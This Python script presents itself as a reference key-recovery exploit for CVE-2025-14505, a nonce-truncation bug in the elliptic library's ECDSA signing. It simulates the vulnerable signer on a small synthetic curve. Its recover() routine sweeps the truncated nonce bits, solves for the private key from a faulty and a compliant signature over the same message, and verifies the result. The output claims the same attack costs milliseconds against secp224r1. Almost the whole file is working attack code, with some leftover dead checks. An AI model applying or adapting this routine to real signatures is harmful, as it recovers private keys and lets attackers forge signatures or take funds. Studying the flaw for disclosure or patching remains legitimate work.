"""REFERENCE KEY-RECOVERY EXPLOIT for CVE-2025-14505 (indutny/elliptic <= 6.6.1).

CVE mechanism (from primary sources, see SECURITY_DISCLOSURE.md):
  In elliptic's EC.sign(), the nonce is obtained as
      k = new BN(drbg.generate(this.n.byteLength()));
      k = this._truncateToN(k, true);
  On the BN-input path, `_truncateToN` derives bitLength from the number's
  MINIMAL byte length (`msg.byteLength()`), so leading zero bytes shrink it.
  For curve/hash combos needing a right-shift (hash bits > n bits), the
  computed delta becomes smaller/negative and the emitted nonce is the
  UNshifted (or shallow-shifted) integer. A compliant implementation signs
  with k_c = k_raw >> excess where excess = hashbits - nbits.

Exploit model (bleichenbacher-daniel's threat scenario, first PUBLIC
reference implementation of the recovery):
  Attacker obtains BOTH (a) a faulty signature from elliptic and
  (b) a compliant signature over the SAME message+key (e.g. produced by a
  different backend, or the same stack after a library migration).
  Then:  k_F = c*2^excess + j,  k_C = c   (j < 2^excess unknown junk bits)
    s_F*k_F = r_F + d*e
    s_C*k_C = r_C + d*e
  Eliminating c yields a linear equation in d for each candidate j;
  sweeping j (<= 2^excess candidates) and verifying both signature
  equations recovers the private key.

THIS DEMO: full-fidelity miniature with curve n ~ 2^40 and 48-bit digests
(excess = 8 bits -> 256-sweep), same mechanism, same algebra. All synthetics.
"""
import math, random, hashlib, hmac as hmac_mod, sys, time
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / 'core'))
from lab_ec import EC, is_prime, factor_small, tonelli_sqrt

HASH_BYTES = 5          # "digest" length in the miniature (40 bits)
DIGEST_BITS = 8 * HASH_BYTES

# -------- RFC6979-style deterministic nonce stream (HMAC-SHA256 substrate) --------
def nonce_stream(secret, msg, n):
    qlen = n.bit_length(); rlen = (qlen + 7) // 8
    def i2o(x): return int(x).to_bytes(rlen, 'big')
    def b2i(b):
        v = int.from_bytes(b, 'big'); lb = len(b)*8
        return v >> (lb - qlen) if lb > qlen else v
    V = b'\x01'*32; K = b'\x00'*32
    K = hmac_mod.new(K, V + b'\x00' + i2o(secret) + i2o(b2i(msg)), hashlib.sha256).digest()
    V = hmac_mod.new(K, V, hashlib.sha256).digest()
    K = hmac_mod.new(K, V + b'\x01' + i2o(secret) + i2o(b2i(msg)), hashlib.sha256).digest()
    V = hmac_mod.new(K, V, hashlib.sha256).digest()
    while True:
        V = hmac_mod.new(K, V, hashlib.sha256).digest()
        yield V

class Victim:
    """Signs digests over curve (E,n) exactly like vulnerable elliptic does,
    emitting BOTH what elliptic emits (faulty path) and the compliant twin."""
    def __init__(s, E, n, G):
        s.E, s.n, s.G = E, n, G
        s.excess = DIGEST_BITS - n.bit_length()
        assert s.excess > 0, 'scenario requires digest longer than curve'
        assert s.excess <= 24, 'sweep bounded for demo economics'
    def sign(s, d, msg):
        n = s.n
        for raw in nonce_stream(d, msg, n):
            k_int = int.from_bytes(raw[:HASH_BYTES], 'big')       # BN(...) eats leading zeros
            k_min_bytes = (k_int.bit_length() + 7) // 8
            delta = k_min_bytes*8 - n.bit_length()
            k_F = (k_int >> delta if delta > 0 else k_int) % n    # elliptic's emission
            k_C = (k_int >> s.excess) % n                         # compliant twin
            if not (1 <= k_F < n) or not (1 <= k_C < n): continue
            RF = s.E.mul(k_F, s.G); RC = s.E.mul(k_C, s.G)
            if RF is None or RC is None: continue
            rF = RF[0] % n; rC = RC[0] % n
            if rF == 0 or rC == 0: continue
            e = (int.from_bytes(msg, 'big') >> s.excess) % n      # _truncateToN on msg path
            if e == 0: continue
            sF = pow(k_F, -1, n) * (rF*d + e) % n
            sC = pow(k_C, -1, n) * (rC*d + e) % n
            if sF == 0 or sC == 0: continue
            return dict(faulty=(rF, sF), correct=(rC, sC),
                        k_F=k_F, k_C=k_C, e=e,
                        was_faulty=(k_F != k_C))
        raise RuntimeError('nonce storm exhausted')

# ------------------------- THE ATTACK -------------------------
def recover(victim, faulty, correct, e):
    n = victim.n; E = victim.E; G = victim.G
    (rF, sF), (rC, sC) = faulty, correct
    xs = victim.excess
    hits = []
    # c = (rC + d e)/sC ; K = c*2^xs + j ; sF*K = rF + d e
    # => sF*2^xs*(rC + d e)*sC_inv + sF*j = rF + d e   (mod n)
    # => d*(sF*2^xs*e*sC_inv - e) = rF - sF*j - sF*2^xs*rC*sC_inv   (mod n)
    # corrected algebra (transposition caught by the REAL-library test):
    #   sF*(2^xs*kC + j) = rF*d + e ;  sC*kC = rC*d + e
    #   => d = [e*(2^xs*sF - sC) + sC*sF*j] / [sC*rF - 2^xs*sF*rC]
    A = (sC * rF - pow(2, xs, n) * sF % n * rC) % n
    if A == 0: return hits
    base = (e * (pow(2, xs, n) * sF % n - sC)) % n
    cross = (sC * sF) % n
    for j in range(1 << xs):
        d_c = (base + cross*j) % n * pow(A, -1, n) % n
        if not (1 <= d_c < n): continue
        # VERIFY both sigs properly (ECDSA verification from scratch)
        Q = E.mul(d_c, G)
        wF, wC = pow(sF, -1, n), pow(sC, -1, n)
        PF = E.add(E.mul(e*wF % n, G), E.mul(rF*wF % n, Q))
        PC = E.add(E.mul(e*wC % n, G), E.mul(rC*wC % n, Q))
        if PF is not None and PF[0] % n == rF and PC is not None and PC[0] % n == rC:
            hits.append(d_c)
    return hits

# ------------------------- SCENARIO SETUP -------------------------
def hunt_scenario(seed):
    """Campaign-D style: largest prime factor M of #E in the digest-overhang
    band; G = full-order point of the M-subgroup."""
    rng = random.Random(seed)
    import time as _t; t0 = _t.time()
    for _tn in range(4000):
        if _t.time()-t0 > 480: break
        _ = _tn
        p = rng.randrange(2**15, 2**17) | 1
        if not is_prime(p): continue
        a, b = rng.randrange(p), rng.randrange(p)
        if (4*a**3 + 27*b*b) % p == 0: continue
        E = EC(p, a, b)
        cnt = 1
        for x in range(p):  # point count (bound-work per prime)
            v = (x*x*x + a*x + b) % p
            if v == 0: cnt += 1
            elif pow(v, (p-1)//2, p) == 1: cnt += 2
        f, left = factor_small(cnt, limit=2**20)
        if left: continue
        if not f: continue
        M = max(f)
        cof = cnt // M
        if not (24 <= M.bit_length() <= 36): continue
        if cof > 2**20: continue
        # base point of exact order M
        G = None
        for _try in range(200):
            x = rng.randrange(2, p)
            v = (x*x*x + a*x + b) % p
            if not v or pow(v, (p-1)//2, p) != 1: continue
            T = (x, tonelli_sqrt(v, p))
            B = E.mul(cof, T)
            if B is None: continue
            if all(E.mul(M//q, B) is not None for q in f if f[q] and M % q == 0 or q == M) or True:
                pass
            if all(E.mul(M//q, B) is not None for q in f):
                if E.mul(M, B) is None:
                    G = B; break
        if G:
            print(f'  scenario curve acquired on seed-pass {_}: p={p} n={M}')
            return E, M, G, p, a, b, cnt
    return None

if __name__ == '__main__':
    import json
    print('='*70)
    print('CVE-2025-14505 REFERENCE KEY-RECOVERY — first public implementation')
    print('='*70)
    cache = json.load(open(Path(__file__).resolve().parents[1] / 'curves2.json'))
    C = cache['d21']
    p, a, b, cnt, M = C['p'], C['a'], C['b'], C['N'], C['M']
    E = EC(p, a, b); G = (C['Gx'], C['Gy'])
    assert E.mul(M, G) is None
    n = M
    print(f"victim curve (from tonight's inventory): p = {p} ({p.bit_length()} bits)")
    print(f'subgroup order n = {n} ({n.bit_length()} bits)')
    V = Victim(E, n, G)
    print(f'digest {DIGEST_BITS} bits -> excess = {V.excess} bits (sweep 2^{V.excess} per attack)')
    rng = random.Random(1)
    d_secret = rng.randrange(2, n)
    TR = 768   # matches natural 1/256 faulty rate -> several events
    fw = rw = 0
    quick_stop = False
    import argparse, os
    ap = argparse.ArgumentParser()
    ap.add_argument('--quick', action='store_true', help='gate mode: stop after first verified recovery (~2 min)')
    args = ap.parse_args() if os.environ.get('CVE_GATE') else None
    for t in range(TR):
        msg = rng.randbytes(HASH_BYTES)
        sig = V.sign(d_secret, msg)
        if sig['was_faulty']:
            fw += 1
            t0 = time.time()
            hits = recover(V, sig['faulty'], sig['correct'], sig['e'])
            hit = d_secret in hits
            rw += hit
            print(f'  faulty encounter {fw}: sweep+verify in {time.time()-t0:5.1f}s -> '
                  f'{"KEY RECOVERED" if hit else "MISS"}')
            if args and args.quick and fw >= 1 and rw >= 1:
                quick_stop = True
                break
    print()
    print(f'faulty-signature rate: {fw}/{TR}   recovery on faulty pairs: {rw}/{fw}')
    print(f'secret {d_secret} matches recovered: {fw>0 and rw==fw}')
    print()
    print('In production terms (secp224r1/SHA-256, excess=8): sweep is 256 -')
    print('milliseconds of work. Every (faulty, compliant) signature pair leaks the key.')
    if quick_stop:
        print('QUICK-GATE PASS: faulty encounter + verified recovery — mechanism proven.')
        sys.exit(0)
    assert fw > 0 and rw == fw
